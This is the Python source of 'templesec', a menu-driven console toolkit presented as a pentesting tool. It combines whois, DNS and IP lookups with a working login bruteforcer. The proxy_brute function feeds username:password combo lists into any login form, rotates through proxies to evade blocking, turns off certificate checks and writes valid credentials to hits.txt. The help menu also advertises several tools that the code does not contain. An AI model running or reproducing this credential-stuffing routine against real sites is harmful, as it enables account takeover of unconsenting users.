import os
import sys
from colorama import Fore
import getpass
import time
import colorama
import socket
import subprocess
import webbrowser
import threading
import requests
import urllib.parse
import urllib.request
from urllib.parse import urlparse
import ipaddress
import random
import re
from pathlib import Path
import dns.resolver
import whois
import urllib3


agent = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"}
colorama.init()
user = getpass.getuser()


ascii = """

            
            
     ______                         
     |    |
_____|    |_____
|               |               
|____      _____| 
    |     |                                 
    |     |
    |     | 
    |     |      
    |     |
    |_____| """

print(Fore.YELLOW + ascii)
time.sleep(0.1)
os.system("cls")
print(Fore.YELLOW + ascii)
time.sleep(0.1)
os.system("cls")
print(Fore.YELLOW + ascii)
time.sleep(0.1)
os.system("cls")
print(Fore.YELLOW + ascii)
time.sleep(0.1)
os.system("cls")
print(Fore.YELLOW + ascii)
time.sleep(0.1)
os.system("cls")


ta = r"""
   __                       __                   
  / /____  ____ ___  ____  / /__  ________  _____
 / __/ _ \/ __ `__ \/ __ \/ / _ \/ ___/ _ \/ ___/
/ /_/  __/ / / / / / /_/ / /  __(__  )  __/ /__  
\__/\___/_/ /_/ /_/ .___/_/\___/____/\___/\___/  
                 /_/   // made by wh1sp //"""

def terminal():
    print()
    os.system("cls")
    print(ta)
    def help():
        os.system("cls")
        toollist = """  
  _                  _                
 | |_ ___ _ __  _ __| |___ ___ ___ __ 
 |  _/ -_) '  \| '_ \ / -_|_-</ -_) _|
  \__\___|_|_|_| .__/_\___/__/\___\__|
               |_|
 ---------------------------------------------
 templesec current tool list | 11/13/2026

     | UTILITIES |
 . pscan: activates port scanner
 . ping: ping
 . myip: gets ur ip
 . obfuscate: activates code obfuscator
 . scrape: web scraper
 . crawl: web crawler

       | OSINT | 
 . whois: whois lookup
 . dnsl: dnslookup
 . ipint: ip intelligence
 . ipgeo: ip geolocation
 . ipinfo: info on ip | isp, coordinates, city, etc
 . metdata: metadata extractor
 
       | WEB |
 . dirb: mini dirb, subdomain finder, etc
 . brutef: website bruteforcer"""
 
        print(toollist)
        print()
        input("> ")
        os.system("cls")
        terminal()

    

    def proxy_brute():
        os.system("cls")
        print(ta)
        print()
        
        urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
        url = input("target url > ").strip()
        user_field = input("username field: ").strip()
        pass_field = input("password field: ").strip()
        fail_text = input("fail message: ").strip()
        combos_path = input("combos file path: ").strip()
        proxies_path = input("proxies file path: ").strip()

        try:
            with open(combos_path, "r", encoding="utf-8") as f:
                combos = [line.strip().split(":", 1) for line in f if ":" in line]
        except Exception as e:
            print(f"Error loading combos: {e}")
            time.sleep(1)
            terminal()

        try:
            with open(proxies_path, "r", encoding="utf-8") as f:
                proxies = [line.strip() for line in f if line.strip()]
        except Exception as e:
            print(f"Error loading proxies: {e}")
            time.sleep(1)
            terminal()

        if not combos or not proxies:
            print("Missing combos or proxies.")
            time.sleep(1)
            terminal()
            

        print(f"Loaded {len(combos)} combos and {len(proxies)} proxies.")
        dead_proxies = set()
        proxy_index = 0
        
        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.5",
            "Connection": "keep-alive"
        }

        for user, password in combos:
            live_proxies = [p for p in proxies if p not in dead_proxies]
            if not live_proxies:
                print("All proxies dead.")
                time.sleep(2)
                terminal()
                
            proxy = live_proxies[proxy_index % len(live_proxies)]
            proxy_index += 1
            
            proxy_dict = {
                "http": f"http://{proxy}",
                "https": f"http://{proxy}"
            }

            try:
                r = requests.post(
                    url,
                    data={user_field: user, pass_field: password},
                    headers=headers,
                    proxies=proxy_dict,
                    timeout=10,
                    verify=False,
                    allow_redirects=True
                )

                if fail_text.lower() not in r.text.lower():
                    print(f"hit found: {user}:{password} | proxy: {proxy}")
                    with open("hits.txt", "a") as f:
                        f.write(f"{user}:{password}\n")
                else:
                    print(f"tried {user}:{password} | proxy: {proxy}")

            except requests.exceptions.ProxyError:
                if proxy not in dead_proxies:
                    dead_proxies.add(proxy)
                    print(f"proxy dead: {proxy}")
            except requests.exceptions.Timeout:
                if proxy not in dead_proxies:
                    dead_proxies.add(proxy)
                    print(f"proxy timeout: {proxy}")
            except Exception:
                pass

            time.sleep(random.uniform(0.5, 1.5))

        print("done. check hits.txt")
        time.sleep(2)
        terminal()

        
    def whoislook():
        os.system("cls")
        print(ta)
        print()

        domaini = input("domain > ").strip()
        if not domaini.startswith(("http://", "https://")):
            domaini = "https://" + domaini
        

        if not domaini:
            print("you didn't enter a domain")
            terminal()

        try:
            information = whois.whois(domaini)

            print()
            print("           WHOIS INFORMATION")
            print()

            print("\n[ DOMAIN ]")
            print("----------------------------------------")
            print("Domain Name:      ", information.domain_name)
            print("Registrar:        ", information.registrar)
            print("WHOIS Server:     ", information.whois_server)
            print("Registry Domain:  ", information.registry_domain_id)

            print("\n[ DATES ]")
            print("----------------------------------------")
            print("Created:          ", information.creation_date)
            print("Updated:          ", information.updated_date)
            print("Expires:          ", information.expiration_date)

            print("\n[ STATUS ]")
            print("----------------------------------------")
            print("Domain Status:    ", information.status)

            print("\n[ NAME SERVERS ]")
            print("----------------------------------------")
            print(information.name_servers)

            print("\n[ REGISTRANT ]")
            print("----------------------------------------")
            print("Name:             ", information.name)
            print("Organization:     ", information.org)
            print("Email:            ", information.emails)
            print("Phone:            ", information.phone)
            print("Address:          ", information.address)
            print("City:             ", information.city)
            print("State:            ", information.state)
            print("Country:          ", information.country)
            print("ZIP:              ", information.zipcode)

            print("\n[ ADMINISTRATIVE CONTACT ]")
            print("----------------------------------------")
            print("Name:             ", information.admin_name)
            print("Organization:     ", information.admin_organization)
            print("Email:            ", information.admin_email)
            print("Phone:            ", information.admin_phone)

            print("\n[ TECHNICAL CONTACT ]")
            print("----------------------------------------")
            print("Name:             ", information.tech_name)
            print("Organization:     ", information.tech_organization)
            print("Email:            ", information.tech_email)
            print("Phone:            ", information.tech_phone)

            input("\nenter to exit > ")
            terminal()
            
        except Exception as error:
                print("\nwhois lookup failed..")
                print("Error:", error)
                terminal()

    def myip():
        os.system("cls")
        print(ta)
        print()
        responseip = requests.get('https://api.ipify.org')
        print(f"Public IP: {responseip.text}")
        print("Local IP: 127.0.0.1")
        input("enter to exit > ")
        terminal()
        
    def dnslookup():
        os.system("cls")
        print(ta)
        print("----------------------------------------------")
        domain1 = input("domain > ")
        
        if not domain1.startswith(("http://", "https://")):
            domain1 = "https://" + domain1
        if not domain1:
            print("You didn't enter a domain!")
            time.sleep(1)
            terminal()


        domainget1 = requests.get(domain1, timeout=5, headers=agent)
        if domainget1.status_code == 200:
            host = urlparse(domain1).hostname
            try:
                dip = socket.gethostbyname(host)
                print()
                print(f"Domain IP: {dip}")
                print(f"Domain: {host}")
                hostname, aliases, addresses = socket.gethostbyname_ex(host)
                print(f"Hostname: {hostname}")

                print("\nA Records:")
                for x in dns.resolver.resolve(host, "A"):
                    print(f"  └── {x}")

                print("\nAAAA Records:")
                for x in dns.resolver.resolve(host, "AAAA"):
                    print(f"  └── {x}")

                print("\nMX Records:")
                for x in dns.resolver.resolve(host, "MX"):
                    print(f"  └── {x}")

                print("\nNS Records:")
                for x in dns.resolver.resolve(host, "NS"):
                    print(f"  └── {x}")

                print("\nTXT Records:")
                for x in dns.resolver.resolve(host, "TXT"):
                    print(f"  └── {x}")
                print()
                input("enter to return > ")
                terminal()

            except socket.gaierror:
                print("could not find domain!")
        
    while True:           
        termselec = input("> ")
        if termselec == "help":
            help()
        if termselec == "dnsl":
            dnslookup()
        if termselec == "whois":
            whoislook()
        if termselec == "brutef":
            proxy_brute()
        if termselec == "myip":
            myip()

    

ascii2 = """
▄▄▄▄▄▄ ▄▄▄▄▄ ▄▄▄▄▄▄▄  ▄▄▄▄▄ ▄▄    ▄▄▄▄▄ ▄▄▄▄▄ ▄▄▄▄▄ ▄▄▄▄▄
  █▓   █▓▄▄  █▓ █▓ █▓ █▓▄▄▀ █▓    █▓▄▄  █▓▄▄▄ █▓▄▄  █▓ ▀▀
  ▄▒   ▄▒▄▄▄ ▄▒ ▄▒ ▄▒ ▄▒    ▄▒▄▄█ ▄▒▄▄▄ ▄▄▄▄▒ ▄▒▄▄▄ ▄▒▄▄▒
                        / inspired by templeos /
                    // pentesting tool //
    [1] start templesec            [2] documentation
    [3] help"""

def main():
    print(ascii2)
    print()
    selec = input(f"{user}@templesec > ")
    if selec == "1":
        terminal()

if __name__ == "__main__":
    main()
